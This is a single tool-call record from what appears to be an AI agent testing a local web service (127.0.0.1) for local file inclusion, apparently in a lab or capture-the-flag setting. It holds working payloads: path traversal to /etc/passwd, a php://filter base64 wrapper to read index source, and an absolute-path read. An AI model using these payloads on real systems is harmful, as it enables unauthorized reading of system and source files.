# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"baseline_post","params":{"query":{"id":"ScriptKiddie"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"正常 post 请求作为基线","tool_name":"do_http_request"},{"identifier":"lfi_traversal","params":{"query":{"id":"../../../../../../etc/passwd"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试基础目录穿越参数","tool_name":"do_http_request"},{"identifier":"lfi_phpfilter","params":{"query":{"id":"php://filter/convert.base64-encode/resource=index"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试 php://filter wrapper","tool_name":"do_http_request"},{"identifier":"page_param_test","params":{"query":{"page":"../../../../../../etc/passwd"},"timeout":10,"url":"http://127.0.0.1:32937/index.php"},"reason":"测试 page 参数是否存在文件包含","tool_name":"do_http_request"},{"identifier":"lfi_generic_payload","params":{"query":{"id":"/etc/passwd"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试绝对路径包含","tool_name":"do_http_request"}],"identifier":"probe_lfi_payloads"}
```

